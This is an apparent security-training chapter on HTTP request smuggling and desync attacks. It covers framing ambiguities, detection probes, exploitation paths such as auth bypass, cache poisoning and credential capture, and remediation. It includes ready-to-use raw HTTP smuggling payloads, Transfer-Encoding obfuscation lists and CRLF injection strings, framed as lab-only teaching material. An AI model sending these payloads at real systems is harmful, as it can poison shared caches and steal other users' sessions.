# 16 — HTTP Request Smuggling and Desync

> **Level:** Advanced → Research · **Impact:** Auth bypass → cache poisoning → request capture/credential theft → queue poisoning → stored XSS at scale · **CWE-444** · **OWASP A05/A06 adjacent**

---

## TL;DR

HTTP request smuggling (HTTP desync) happens when a **front-end (proxy/CDN/load balancer)** and a **back-end server** disagree about where one HTTP request ends and the next begins. The attacker crafts a request whose body is interpreted differently by the two layers; the leftover bytes become the start of the **next** request on the shared connection. Consequences include bypassing access controls, poisoning caches for other users, capturing other users' requests (including credentials/tokens), and turning reflected XSS into mass stored XSS. Root cause: ambiguous `Content-Length`/`Transfer-Encoding` parsing, header obfuscation, HTTP/2→HTTP/1.1 downgrade differences, or connection-reuse without clearing state. Fix: normalize/reject ambiguous framing at the edge, use HTTP/2 end-to-end with strict validation, strip hop-by-hop ambiguity, disable back-end connection reuse when suspect, and patch proxy/backend to RFC-compliant parsing.

> **Safety:** Request smuggling can corrupt shared connections and affect other users. Test only in labs, or in programs that explicitly allow it with strict rules (single connection, own requests, no cache poisoning of real users). Many bug bounty programs exclude smuggling or require coordination. Default to lab reproduction.

---

## 1. First principles

### 1.1 HTTP/1.1 framing

A request has a start line, headers, and an optional body. The body length is determined by one of:

- **`Content-Length` (CL)** — number of bytes.
- **`Transfer-Encoding: chunked` (TE)** — body sent in chunks terminated by a zero-length chunk (`0\r\n\r\n`).

Ambiguity arises when both are present, malformed, duplicated, obfuscated, or handled differently by front-end and back-end. RFC 9112 says if both `Transfer-Encoding` and `Content-Length` are present, `Transfer-Encoding` overrides `Content-Length` and the message is suspicious; intermediaries should reject or normalize. Many stacks don't.

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

If proxy uses CL (13 bytes) and backend uses TE (sees `0` → end), the backend treats `SMUGGLED` as the start of the next request on the connection.

### 1.2 Core desync variants

| Variant | Front-end uses | Back-end uses | Result |
|---|---|---|---|
| **CL.TE** | `Content-Length` | `Transfer-Encoding: chunked` | Front-end forwards entire body; backend stops early at `0`, leftover is next request |
| **TE.CL** | `Transfer-Encoding` | `Content-Length` | Front-end stops at chunk terminator; backend reads CL bytes, consuming part/all of next request as body |
| **TE.TE** | Both parse TE, but one is fooled by obfuscation | One ignores/does not decode header | One side falls back to CL |
| **CL.CL** | CL | CL | Different CL values/duplicate CL parsed differently |
| **H2.CL / H2.TE** | HTTP/2 front-end | HTTP/1.1 backend | Front-end converts H2 to H1 using `content-length` pseudo-header or TE header not validated; backend sees extra bytes |
| **CL.0** | `Content-Length` | Backend ignores body length for certain requests (e.g., static files, redirects) | Request body becomes next request; client-side desync and cache poisoning |
| **Header injection / CRLF** | — | — | Smuggling via `\r\n` in header values/folded headers |

### 1.3 Connection reuse is the multiplier

Proxies and load balancers pool connections to backends and serve multiple users over them. Smuggled bytes left in the TCP stream are interpreted as the beginning of **the next user's request** on that connection. Depending on architecture:

- **Cache poisoning:** smuggle a request to a cacheable URL whose response is attacker-controlled (e.g., redirect to `$ATTACKER`, XSS), then the next requests get the poisoned response.
- **Auth bypass:** smuggle a request that reaches a backend route the front-end would block, or confuse front-end auth checks with the backend's interpretation.
- **Request capture:** smuggle a request that appends the victim's request to a parameter or stores it (e.g., redirect/error pages), leaking session cookies/tokens.
- **Bypass rate limits/WAF:** front-end sees benign requests; backend sees attacker-controlled requests.

### 1.4 Why it persists

- Proxies/CDNs and origin servers are built by different teams with different HTTP parsers (Node, nginx, Apache, IIS, Java, Go, Envoy, HAProxy, Varnish, etc.).
- "Hop-by-hop" header handling differs; `Transfer-Encoding` obfuscation (`chunked`, `Chunked`, `chunked `, `\tchunked`, `xchunked`, duplicated headers) is interpreted inconsistently.
- HTTP/2 → HTTP/1.1 translation loses or misvalidates forbidden headers (`transfer-encoding`, `connection`, `content-length`) or allows CRLF in header values.
- New edge stacks (H2, H3, gRPC-Web) add layers; old backends remain HTTP/1.1.

---

## 2. Where it lives

| Component | Role | Smuggling relevance |
|---|---|---|
| CDN / reverse proxy (Cloudflare, Akamai, Fastly, CloudFront, nginx, Envoy, HAProxy, Varnish) | Front-end | Parser, normalization, H2→H1 translation, connection reuse, cache |
| Load balancer / API gateway (AWS ALB, GCP LB, Kong, Traefik, Azure App Gateway) | Front-end | TE/CL handling, header rewriting |
| Web server / app server (nginx, Apache, IIS, Node/Express, Tomcat, Jetty, Gunicorn, uWSGI, Go net/http, Spring) | Back-end | Parser, CL/TE behavior, connection keep-alive |
| Application framework | Either | Route handling, body parsing, header trust |
| Cache layer | Between | Stores poisoned responses |

**Typical deployment with desync:** CDN/proxy in front of an origin that supports keep-alive connection reuse. Variants: multi-layer proxies (CDN → LB → ingress → app), where **any adjacent pair** can disagree.

---

## 3. Detection ladder

> **Read first:** Detection probes can leave bytes in a backend connection and affect subsequent requests. Use only in labs, or on a target whose rules explicitly allow smuggling testing, with single connections and careful cleanup. Prefer Burp's **HTTP Request Smuggler** extension in "detect" modes against authorized scopes; it tries to minimize impact, but timing probes still touch shared infrastructure.

### Level 0 — Fingerprint architecture

- Identify CDN/proxy/WAF via headers (`Server`, `Via`, `X-Cache`, `CF-Ray`, `X-Amz-Cf-Id`, `X-Served-By`, cookies), DNS, certificate, and behavior differences.
- Determine HTTP versions supported (HTTP/1.1, HTTP/2, HTTP/3) via curl (`--http1.1`, `--http2`, `--http3`) and browser devtools.
- Check whether backend connections are reused (keep-alive) and whether the front-end normalizes `TE`/`CL`.

### Level 1 — Timing-based detection (safe, lab/authorized only)

Use a request that one side treats as ending early and the other as waiting for more body bytes. A delay reveals the disagreement.

**CL.TE timing probe** (front-end uses CL, backend uses TE; backend waits for next chunk):

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

1
A
```

With CRLF line endings, the first 4 bytes of the body are `1\r\nA`, which is exactly what the CL front-end forwards. If the backend uses TE, it reads chunk size `1` and data `A`, then waits for the chunk terminator and next chunk, so the response is delayed. If both sides use CL, the backend reads the 4-byte body and responds immediately.

**TE.CL timing probe** (front-end uses TE, backend uses CL):

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

X
```

The terminating chunk `0\r\n\r\n` is 5 bytes, while `Content-Length: 6` asks for 6. A TE front-end sees the `0` chunk as the end of the request and forwards only those 5 bytes; a CL backend then waits for the missing 6th byte, causing a response delay. (Recount for your exact payload; Burp HTTP Request Smuggler computes lengths and probes safely.)

### Level 2 — Differential response (confirmation in lab)

Send a request with a smuggled prefix that would change the response of the *next* request on the same connection (e.g., a request to `/404` followed by smuggled `GET /admin` or a redirect). Observe the second response. In labs, the classic CL.TE proof:

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: 13
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

Adapt lengths precisely. Next request on the same connection returns the 404 response (or the smuggled route's response), proving desync.

### Level 3 — Variant matrix (labs)

Use **Burp HTTP Request Smuggler** extension:
- "Detect request smuggling" (timing/differential probes) — selects appropriate probes based on HTTP version.
- "Smuggle attack" for escalating (authorized scope/lab only).

Manual variants to test in controlled labs:

| Probe family | Header tricks |
|---|---|
| CL.TE / TE.CL | Basic TE+CL order, `Transfer-Encoding: chunked` before/after `Content-Length` |
| TE.TE obfuscation | `Transfer-Encoding: chunked` + `Transfer-Encoding: x`, `Transfer-Encoding: chunked `, `Transfer-Encoding:\tchunked`, `Transfer-Encoding: xchunked`, `Transfer-Encoding: chunked, identity`, line folding, `Transfer-Encoding: Chunked` |
| Duplicate CL | `Content-Length: 5` + `Content-Length: 6`, same/different values, `Content-Length: 5, 6` |
| H2.CL / H2.TE | HTTP/2 request with `content-length` mismatch or `transfer-encoding: chunked` header (if front-end passes it through) |
| CL.0 | Body on a request where backend ignores body (static files, redirects) → next request desync |
| CRLF in H2 | `\r\n` in header value or pseudo-header to inject H1 headers |

### Level 4 — H2 and client-side desync

- **H2.CL:** front-end accepts HTTP/2, converts to HTTP/1.1 to backend. Send a POST with `content-length: 0` (or mismatched) and body data in a DATA frame; if backend uses CL and front-end forwards body, next request is smuggled.
- **H2.TE:** send `transfer-encoding: chunked` header in an HTTP/2 request; some front-ends fail to strip/reject it and forward to H1 backend, creating TE ambiguity.
- **Client-side desync (CL.0):** a browser is tricked into sending a request with a body to an endpoint that ignores `Content-Length` (e.g., static file/redirect), leaving the body as a second request on the browser's connection to the server. Useful when the attacker can make the victim's browser issue requests to the target (e.g., via fetch) — no proxy needed in some cases.

---

## 4. Exploitation ladder

> All exploitation examples are for labs/authorized programs. Do not poison shared caches or capture real users' requests.

### 4.1 Bypass front-end access controls (auth bypass)

Front-end enforces auth/role on `/admin`, but backend routes based on the smuggled request:

```http
POST / HTTP/1.1
Host: $TARGET
Content-Length: <n>
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: $TARGET
X-Ignore: X
```

If the front-end treats the smuggled request as part of the first request body while the backend processes it as a separate request after the first, the backend `/admin` request may not carry the front-end's auth requirement (or the front-end's response mapping gets confused). Exact exploit depends on architecture and where auth is enforced.

### 4.2 Cache poisoning → stored XSS at scale

1. Find a cacheable resource whose response can be influenced by request headers/body (e.g., redirect, error page, static file path).
2. Smuggle a request such that the **next** request's response (which the cache stores under a public URL) contains attacker-controlled content — e.g., a redirect to `$ATTACKER` or an XSS payload in a response body.
3. The next request to that URL (by any user) receives the poisoned response from cache.
4. Only test cache poisoning in labs or programs that explicitly allow it with coordination; do not serve malicious content to real users.

Detailed chain: [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md).

### 4.3 Request/credential capture

By smuggling a partial request (e.g., a request that causes the backend to wait for more bytes), the **next user's request** on the same backend connection can be appended to a stored field or reflected:

- Endpoints that store or reflect request bodies/headers (profile update, search, 404 echo, redirect `Location`).
- Captures `Cookie`, `Authorization`, `X-Forwarded-*` headers from the next request in the backend's response/logs.
- Only demonstrate with your own second connection/account; redact immediately; report as high severity. Never capture real user sessions.

### 4.4 Bypassing WAF/rate limits

Front-end WAF inspects the outer request; smuggled inner request reaches the backend unfiltered (or vice versa). Useful in labs to bypass edge rules, but if the only impact is bypassing a WAF, triage may focus on the smuggling primitive itself.

### 4.5 Response queue poisoning (advanced)

By smuggling a complete request that gets a response, you desynchronize the queue of responses: subsequent requests receive responses intended for other requests on the connection. In labs, this can expose another user's response (including session data) or let an attacker receive the response intended for the victim. Extremely risky in shared environments; lab-only unless explicitly authorized and coordinated.

### 4.6 CL.0 and client-side desync

- Find endpoints that ignore the request body while still accepting POST (e.g., static files, redirects, 404 handlers). A `POST /static/x.js` with a body may cause the backend to treat the body as the next request (CL.0).
- If the front-end routes connections per client and the browser keeps the connection alive, an attacker page can trigger a desync **from the victim's browser** (via `fetch` with `keepalive`/same-origin navigation), potentially poisoning the victim's view of the site or their own requests.
- Detection: send a `POST` with a body to a static/redirect endpoint, followed by a `GET` on the same connection; observe mismatch.

---

## 5. Payloads and contexts

> Copy-ready starters: [payloads/header-cache-smuggling.md](../payloads/header-cache-smuggling.md). Lengths below must be computed per target (`\r\n` counts 2 bytes; chunk size is hex). Use Burp HTTP Request Smuggler for accurate automated probes.

### 5.1 CL.TE baseline (lab)

```http
POST / HTTP/1.1
Host: $TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked
Connection: keep-alive

0

SMUGGLED
```

Byte count for this body (all line endings CRLF): `0\r\n\r\n` is 5 bytes and `SMUGGLED` is 8 bytes, so `Content-Length: 13` covers the whole body. The front-end uses CL and forwards all 13 bytes; the backend uses TE, sees the `0` chunk as the end of the request, and treats `SMUGGLED` as the start of the next request. Recount for every payload you change.

### 5.2 TE.CL baseline (lab)

```http
POST / HTTP/1.1
Host: $TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

Byte count (all line endings CRLF): the chunk size `5c` is hex for 92, and the chunk data from `GPOST / HTTP/1.1` through `x=1` is exactly 92 bytes, followed by CRLF, then the terminating `0\r\n\r\n`. The front-end uses TE, consumes the whole chunked body, and forwards it; the backend uses CL=4, reads only `5c\r\n` as the body, and treats `GPOST / HTTP/1.1...` as the start of the next request. The `GPOST` method is a harmless detection artifact — a real lab exploit replaces it with `GET /admin HTTP/1.1` and adjusts the chunk size to match.

### 5.3 TE.TE obfuscation variants (lab)

Each pair below is an alternative header set to try (blank line separates pairs):

```text
Transfer-Encoding: chunked
Transfer-Encoding: xchunked

Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding: chunked
Transfer-Encoding: identity

Transfer-Encoding: chunked 
Transfer-Encoding: chunked\t

Transfer-Encoding: Chunked
Transfer-Encoding: xchunked

X-Transfer-Encoding: chunked
Transfer-Encoding: chunked, identity
```

In each pair, one server accepts `chunked` and the other ignores or rejects the malformed/duplicate TE header and falls back to CL. Which side is which determines whether you get CL.TE or TE.CL.

### 5.4 H2.CL starter (lab, HTTP/2)

In Burp Repeater (HTTP/2), send a POST with body but set `content-length: 0` (or omit/mismatch) so front-end forwards body while backend uses CL; then observe the next request. Some front-ends reject mismatched CL; exact construction depends on the stack.

### 5.5 H2.TE starter (lab)

HTTP/2 request with header:

```text
transfer-encoding: chunked
```

If the H2 front-end forwards it to an H1 backend, the backend may parse chunked body while the front-end counted DATA frames differently. Many front-ends now strip/reject this; test per CDN/proxy version.

### 5.6 CL.0 starter (lab)

```http
POST /static/logo.png HTTP/1.1
Host: $TARGET
Content-Length: 47
Connection: keep-alive

GET /admin HTTP/1.1
Host: $TARGET
X-Ignore: X
```

`Content-Length: 47` equals the 47 bytes of the trailing `GET /admin...` request with `$TARGET` as a 7-character hostname; recount for your exact hostname/path. If the backend ignores the body for static files and the front-end forwards it on a keep-alive connection, the backend parses the next request on that connection as `/admin`. Front-end routing and pooling must allow reuse for this to work; test in a lab replica.

### 5.7 CRLF / header injection contexts

```text
value\r\nTransfer-Encoding: chunked
value\r\nContent-Length: 10
```

In H2, header values with CRLF are usually rejected; older front-ends may forward them. In H1, header folding (`obs-fold`) or invalid characters may split interpretations.

---

## 6. Bypass / parser differential matrix

| Defense / behavior | What it prevents | Bypass idea | Notes |
|---|---|---|---|
| Rejects requests with both CL and TE | Basic CL.TE/TE.CL | Obfuscated TE variants (double header, spacing, case, `xchunked`) that one side ignores | TE.TE |
| Whitelists `Transfer-Encoding: chunked` | Basic TE.TE | Duplicate TE headers where first is chunked, second ignored/rejected differently; `Transfer-Encoding: chunked, identity` | Depends on parser |
| Normalizes duplicate CL | CL.CL | Conflicting values, comma lists (`Content-Length: 5, 6`), leading `+`/`0x`, whitespace; acceptance varies by parser | Some servers accept lists |
| H2 front-end strips TE | H2.TE | CL mismatch via `content-length` pseudo-header; CRLF injection in H2 header values; downgrade path for specific routes | H2.CL |
| Ignores body on static/redirect | CL.0 | Other endpoints/methods that ignore the body (HEAD, GET with body, 404, OPTIONS), or HTTP/2 downgrade | CL.0 |
| No backend keep-alive reuse | Queue poisoning/request capture | Each request on a new connection; desync impact is reduced, but response-queue effects can still occur in some proxy architectures | Architecture-specific |
| Per-request WAF inspection | Smuggled request payloads | Inner request not inspected; obfuscated framing hides payload | WAF bypass via desync |
| TLS between hops | Plaintext injection | Desync works regardless of TLS; connection reuse still shared at HTTP layer | Not a defense |
| HTTP/2 end-to-end (no H1 backend) | H1 framing ambiguity | H2-specific bugs (CL/TE pseudo-headers, CRLF, request splitting in HTTP/2 implementations), downgrade at edge | Evolving research |

---

## 7. Edge cases and research notes

- **Multi-layer chains:** CDN → LB → ingress → app. Different pairs may disagree (e.g., CDN vs LB is TE.TE, LB vs app is CL.TE). Detection must target the right hop; Burp HTTP Request Smuggler supports some multi-layer variants, and research tools exist for complex setups.
- **HTTP/3 (QUIC):** front-ends often terminate H3 and convert to H1/H2; same downgrade risks apply. Test only in authorized labs.
- **Different endpoints/routes may use different backends** (static vs API vs admin). Smuggling may work only on routes that hit a vulnerable pair.
- **Response queue poisoning vs request smuggling:** queue poisoning often requires precise sequence alignment and can expose other users' responses; treat as critical and stop at first evidence.
- **Connection reuse heuristics:** front-ends may reuse connections only for certain clients/routes or after keep-alive timeouts; timing probes can be flaky under load. Multiple repeats and negative controls are essential.
- **H2 `:path` with CRLF / invalid chars:** most H2 stacks reject these; older or non-conformant ones may forward them to H1 and split requests.
- **False positives:** timing can be affected by rate limits, slow endpoints, or backend workers. Use differential response confirmation in labs; don't report based on one slow response.
- **Testing hygiene:** run smuggling probes only against a lab replica or a program that explicitly permits them, never against shared production caches without coordination, and stop at the first sign of another user's data.

---

## 8. Chains

| Primitive | Next link | Final impact |
|---|---|---|
| CL.TE / TE.CL desync | Poison cache with attacker response | Mass stored XSS / redirect ([chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md)) |
| Smuggled inner request | Bypass front-end auth/role checks | Admin access / data access |
| Queue poisoning | Next user receives attacker response; attacker captures victim response | Session/token theft, ATO |
| Request capture | Leak `Cookie`/`Authorization` of next request | ATO, API compromise |
| WAF bypass via desync | Send blocked payloads to backend | SQLi/XSS/RCE as if no WAF |
| CL.0 client-side desync | Victim browser connection poisoned | Victim-specific cache poison/XSS |
| Smuggling + cache | Store redirect to attacker | OAuth code/token theft, phishing |

Related: [17 Cache poisoning and deception](17-cache-poisoning-deception.md), [18 Host header/CRLF](18-host-header-open-redirect-crlf.md), [bypass/01-encoding-and-parsers.md](../bypass/01-encoding-and-parsers.md).

---

## 9. Real-world patterns

1. **CDN + H1 origin** is the classic setup; CDN terminates H2/H3, re-encodes to H1. H2.CL/H2.TE and TE.TE variants have affected major CDNs/proxies historically; vendors patch and new variants appear. Always test against the specific stack version (in scope/lab).
2. **CL.0 on static files/redirects** is common because framework routers skip body parsing for those routes while the front-end still accepts a body; client-side desync makes it exploitable without a proxy misconfiguration (research by James Kettle, "Browser-Powered Desync Attacks").
3. **Response queue poisoning** can leak other users' responses (including credentials) without any cache; programs often treat this as critical. Test in labs first and stop immediately if you see another user's data.
4. **WAF bypass via smuggling** shows that edge filtering can be bypassed even when the WAF itself is "working"; the root fix is framing normalization/end-to-end HTTP/2.
5. **Parser differentials persist** because every proxy/server implements HTTP parsing slightly differently; framing ambiguity is a systemic risk, not a single CVE.
6. **Defenders should:** normalize/reject ambiguous requests at the edge, strip hop-by-hop headers, use HTTP/2 end-to-end with strict validation, avoid reusing backend connections across trust boundaries where feasible, keep proxy/backend patched, and test with HTTP Request Smuggler in CI/staging.

---

## 10. Tooling

- **Burp Suite + HTTP Request Smuggler** extension (PortSwigger) — detection and exploitation helpers; use "Detect request smuggling" and study the attack attempts. Works with HTTP/1.1 and HTTP/2 in recent versions.
- **Burp Repeater** — manual H1/H2 requests; enable "Allow HTTP/2 alpn" / HTTP/2 support.
- **curl** — `--http1.1`, `--http2`, `--http2-prior-knowledge`, `--raw` for manual framing tests (but curl normalizes some things; Burp gives more control).
- **Custom TCP/TLS client (Python/Scapy/socket)** — for lab framing experiments; compute byte lengths carefully.
- **smuggler** tools / research scripts (e.g., `defparam/smuggler`, `anshumanpattnaik/http-request-smuggling`) — dated but useful for lab learning; verify behavior against current stacks.
- **Labs:** PortSwigger Web Security Academy request smuggling labs (CL.TE, TE.CL, TE.TE obfuscation, H2.CL, H2.TE, CL.0, client-side desync, response queue poisoning); local nginx/HAProxy/Node/Envoy setups to reproduce differentials.

---

## 11. Remediation

### Primary (edge and origin)

1. **Reject ambiguous framing.** At the front-end, reject requests containing both `Transfer-Encoding` and `Content-Length`, duplicate/conflicting `Content-Length`, invalid/obfuscated `Transfer-Encoding`, or TE with anything other than a single `chunked` value. Normalize or reject, consistently across all hops.
2. **Use HTTP/2 end-to-end** (or HTTP/1.1 end-to-end) and validate forbidden headers strictly during downgrade. Strip hop-by-hop headers including `Transfer-Encoding`, `Connection`, `Keep-Alive`, `TE`, `Upgrade`, `Proxy-*` at each boundary. Never forward `transfer-encoding` from H2 to H1 backends.
3. **Disable backend connection reuse** where feasible (e.g., `proxy_http_version 1.1` + `Connection: close` to origin, or per-request connections) as mitigation, at a performance cost. Better: fix parser consistency and isolate pools.
4. **Patch and configure consistently:** keep CDN/proxy/LB/app server updated; use RFC-compliant parsers with strict mode; verify behavior of every hop in your chain. Ensure only one layer handles framing (e.g., edge normalizes and sets canonical CL, strips TE; origin trusts the edge's canonical framing).
5. **H2 hardening:** reject CL/TE in H2 requests that don't match DATA frames; reject CRLF/invalid characters in header values and pseudo-headers; disable H2→H1 downgrade where possible or enforce strict translation.

### Defense in depth

- Do not share backend connections across different trust zones/users if avoidable; isolate static vs dynamic backends.
- Cache: don't cache responses with ambiguous/scarce keys; include relevant headers in cache keys; use `Vary`; serve `Cache-Control: private` for authenticated content.
- WAF/edge request limits: reject suspicious header combinations; monitor for desync indicators (unconsumed data, repeated 400s, upstream timeouts).
- Run smuggling detection in staging/CI with HTTP Request Smuggler; include proxy+origin version updates in regression tests.
- Logging: correlate front-end and back-end request IDs; alert on response mismatches/queue anomalies.
- Bug bounty/coordination: document safe-testing rules for researchers; many programs disallow live smuggling tests.

---

## 12. Checklist

- [ ] Confirmed testing is allowed for smuggling on this scope (or use a lab replica of the stack)
- [ ] Fingerprinted proxy/CDN, HTTP versions, backend server, cache behavior
- [ ] Tested CL.TE and TE.CL timing/differential probes with single connections (lab/authorized)
- [ ] Tested TE.TE obfuscation variants (case, spacing, duplicate headers, `xchunked`, comma values)
- [ ] Tested duplicate/conflicting `Content-Length`
- [ ] Tested H2.CL and H2.TE (if H2 supported / H2→H1 downgrade)
- [ ] Tested CL.0 on static/redirect/body-ignoring endpoints and client-side desync feasibility (lab)
- [ ] Evaluated connection reuse / cache interaction; did not poison real-user cache
- [ ] Did not capture real users' cookies/requests; used own second connection/account for proof
- [ ] Stopped immediately on signs of user impact; documented architecture and exact bytes/requests
- [ ] Report includes raw request, byte counts, observed vs expected behavior, root cause (which hop disagrees), and edge/origin remediation

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — HTTP request smuggling labs (CL.TE, TE.CL, TE.TE, H2.CL, H2.TE, CL.0, client-side desync, response queue poisoning, cache poisoning via smuggling).
- **Burp HTTP Request Smuggler** extension documentation (PortSwigger).
- **PortSwigger Research (James Kettle):**
  - "HTTP Desync Attacks: Request Smuggling Reborn" (2019)
  - "HTTP/2: The Sequel is Always Worse" (2021)
  - "Browser-Powered Desync Attacks: A New Frontier in HTTP Request Smuggling" (2022)
  - "Smashing the State Machine: The True Potential of Web Race Conditions" (2023 — adjacent timing research)
- **RFC 9112** (HTTP/1.1), **RFC 9113** (HTTP/2); CWE-444.
- **smuggler** tools and labs (e.g., PortSwigger labs; local Docker nginx/HAProxy/Node/Envoy topologies).
- "HTTP Request Smuggling" write-ups from major CDN bug bounties (for patterns, not targets).

**Next:** [17 Cache poisoning and deception](17-cache-poisoning-deception.md) · [Chains: smuggling → cache poison](../chains/06-request-smuggling-to-cache-poison.md) · [Payload card: header/cache/smuggling](../payloads/header-cache-smuggling.md) · [Bypass: encoding and parsers](../bypass/01-encoding-and-parsers.md)
